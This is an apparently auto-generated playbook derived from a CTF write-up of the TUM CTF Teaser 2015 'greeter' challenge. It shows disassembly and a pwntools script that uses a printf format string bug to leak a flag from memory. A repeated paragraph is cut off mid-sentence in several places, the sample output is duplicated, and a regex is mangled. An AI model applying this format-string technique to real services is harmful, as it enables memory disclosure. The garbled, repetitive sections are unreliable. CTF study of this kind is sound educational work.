# TUM CTF Teaser 2015: greeter

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-76986484EDFB2C3D`
> Repository: ctfs/write-ups-2015
> Original path: tum-ctf-teaser-2015/pwn/greeter/README.md
> Source: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/tum-ctf-teaser-2015/pwn/greeter/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** Tum CTF Teaser 2015
**Difficulty:** 

## Description

by f0rki This was the first challenge in the pwn category and was pretty easy to solve. The service asks us for our name and then tells us to pwn harder. After a quick look at the disassembly with radare2 wee can see that there are two consecutive calls to printf to print the Pwn harder, $name! string. And the format string argument seems to be something non-constant. This smells like a format string vulnerability. Yes! So we have a pretty straight forward format string vulnerability. At the start of the main function we have code that reads the flag.txt file and stores it at a location which is apparently not randomized by ASLR. So we now have to craft a format string that prints the flag.

## Concept

by f0rki This was the first challenge in the pwn category and was pretty easy to solve. The service asks us for our name and then tells us to pwn harder. After a quick look at the disassembly with radare2 wee can see that there are two consecutive calls to printf to print the Pwn harder, $name! string. And the format string argument seems to be something non-constant. This smells like a format string vulnerability. Yes! So we have a pretty straight forward format string vulnerability. At the start of the main function we have code that reads the flag.txt file and stores it at a location which is apparently not randomized by ASLR. So we now have to craft a format string that prints the flag.

## Objective

Reproduce the documented solution for TUM CTF Teaser 2015: greeter and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

netcat, python, pwntools, file, radare2

## Phases

### analysis: Write-up

by f0rki This was the first challenge in the pwn category and was pretty easy to solve. The service asks us for our name and then tells us to pwn harder. After a quick look at the disassembly with radare2 wee can see that there are two consecutive calls to printf to print the Pwn harder, $name! string. And the format string argument seems to be something non-constant. This smells like a format string vulnerability. Yes! So we have a pretty straight forward format string vulnerability. At the sta

Documented artifact:
0x004006d1    bf9f084000     mov edi, str._e_34mPwn_harder_ ; str._e_34mPwn_harder_ ; greeter.c:29  
0x004006d6    31c0           xor eax, eax
0x004006d8    e8c3feffff     call sym.imp.printf
0x004006dd    4889df         mov rdi, rbx                  ; greeter.c:30  
0x004006e0    31c0           xor eax, eax
0x004006e2    e8b9feffff     call sym.imp.printf
0x004006e7    bfb1084000     mov edi, str.__e_0m           ; "!.[0m" @ 0x4008b1 ; greeter.c:31  
0x004006ec    e87ffeffff     call sym.imp.puts

**Expected:** Hi, what's your name?
adsfasdf
Pwn harder, asdfasdf!
...
Hi, what's your name?
%x 
Pwn harder, 60be2f50!

### analysis: Write-up (command 2)

by f0rki This was the first challenge in the pwn category and was pretty easy to solve. The service asks us for our name and then tells us to pwn harder. After a quick look at the disassembly with radare2 wee can see that there are two consecutive calls to printf to print the Pwn harder, $name! string. And the format string argument seems to be something non-constant. This smells like a format string vulnerability. Yes! So we have a pretty straight forward format string vulnerability. At the sta

Documented artifact:
0x00400619    bf96084000     mov edi, str.flag.txt         ; "flag.txt" @ 0x400896
0x0040061e    e8bdffffff     call sym.imp.fopen
0x00400623    4885c0         test rax, rax
0x00400626    0f84d8000000   je 0x400704                  
0x0040062c    4889c2         mov rdx, rax                  ; greeter.c:18  
0x0040062f    be00010000     mov esi, 0x100
0x00400634    bfa00c6000     mov edi, obj.flag             ; obj.flag
0x00400639    4889c5         mov rbp, rax
0x0040063c    e87fffffff     call sym.imp.fgets

**Expected:** Hi, what's your name?
adsfasdf
Pwn harder, asdfasdf!
...
Hi, what's your name?
%x 
Pwn harder, 60be2f50!

### analysis: Write-up (command 3)

by f0rki This was the first challenge in the pwn category and was pretty easy to solve. The service asks us for our name and then tells us to pwn harder. After a quick look at the disassembly with radare2 wee can see that there are two consecutive calls to printf to print the Pwn harder, $name! string. And the format string argument seems to be something non-constant. This smells like a format string vulnerability. Yes! So we have a pretty straight forward format string vulnerability. At the sta

```python
from pwn import *  # NOQA

context.log_level = 'debug'

p = remote("1.ctf.link", 1030)
#p = process("./greeter")
velf = ELF("./greeter")
flagaddr = velf.symbols["flag"]
log.info("Flag addr = 0x{:x}".format(flagaddr))

#fmtstr = ""
fmtstr = "AAAA" * 2
fmtstr += r"%9$s"
fmtstr += "BBBB"
#fmtstr += r"%9$x"
fmtstr += p64(flagaddr)
fmtstr += p64(flagaddr)
fmtstr += p64(flagaddr)

p.recvline()
p.sendline(fmtstr)
line = p.recv()
log.info(line)
m = re.search("(<REDACTED_FLAG>", line)
if m:
    log.info("found flag: " + m.groups()[0])
p.clean_and_log()
```

**Expected:** Hi, what's your name?
adsfasdf
Pwn harder, asdfasdf!
...
Hi, what's your name?
%x 
Pwn harder, 60be2f50!

## Source

- Repository: `ctfs/write-ups-2015`
- Path: `tum-ctf-teaser-2015/pwn/greeter/README.md`
- Commit: `172d7cf5cfc238804e127e299868365bec1c19ee`
- URL: https://github.com/ctfs/write-ups-2015/blob/172d7cf5cfc238804e127e299868365bec1c19ee/tum-ctf-teaser-2015/pwn/greeter/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
